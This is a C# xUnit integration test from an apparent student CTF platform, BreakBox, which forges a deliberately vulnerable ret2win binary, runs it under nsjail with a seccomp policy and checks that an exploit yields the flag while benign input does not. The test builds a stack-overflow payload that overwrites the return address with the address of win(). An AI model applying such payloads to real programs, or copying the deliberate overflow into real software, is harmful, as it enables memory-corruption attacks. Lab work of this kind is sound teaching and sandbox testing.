// BreakBox. Written by Max-Anton Horvat. Complex Software Systems (S6).
// Signature 0x4D414836 = "MAH6" in ASCII (my initials + semester 6). I wrote this.

using System.Text;
using Xunit;
using BreakBox.Forge;

namespace BreakBox.Forge.Tests;

// The real proof of the host, end to end on Linux (the CI forge-native leg / WSL): forge an actual Level 5
// target, host it behind the real nsjail with the production confinement flags, and show the sandbox hands
// back the flag to a working exploit but nothing to benign input. Because the default seccomp policy is
// DEFAULT KILL, a wrong allowlist would kill the target at startup and no flag would ever appear, so this
// also proves the policy is right. Skips cleanly where nsjail or the toolchain is absent (a Windows leg).
public class NsjailHostIntegrationTests
{
    [SkippableFact]
    public void A_hosted_target_yields_its_flag_to_a_working_exploit_and_nothing_to_benign_input()
    {
        Skip.IfNot(
            OperatingSystem.IsLinux() && NativeTools.Available("nsjail", "gcc", "nm", "objdump"),
            "needs nsjail and the gcc toolchain (the Linux CI leg / WSL)");

        using var work = new TempDir();
        var target = new TargetForge(new GccCompiler()).Build("level5-host", work.Root);   // None rung: ret2win
        var host = new NsjailHost();

        // the ret2win payload: fill the buffer and the saved frame pointer, then overwrite the saved
        // return address with &win. The offset is read from the real binary, not guessed.
        var payload = new byte[target.ReturnOffset + 8];
        Array.Fill(payload, (byte)'A', 0, target.ReturnOffset);
        Pwn.P64(target.WinAddress).CopyTo(payload, target.ReturnOffset);

        var pwned = host.Run(target.ElfPath, payload);

        Assert.False(pwned.TimedOut);
        Assert.Contains(target.Flag, Encoding.ASCII.GetString(pwned.StdOut), StringComparison.Ordinal);

        // benign input: the jailed target reads it, returns normally, and never reaches win()
        var benign = host.Run(target.ElfPath, Encoding.ASCII.GetBytes("hello\n"));

        Assert.DoesNotContain(target.Flag, Encoding.ASCII.GetString(benign.StdOut), StringComparison.Ordinal);
    }
}
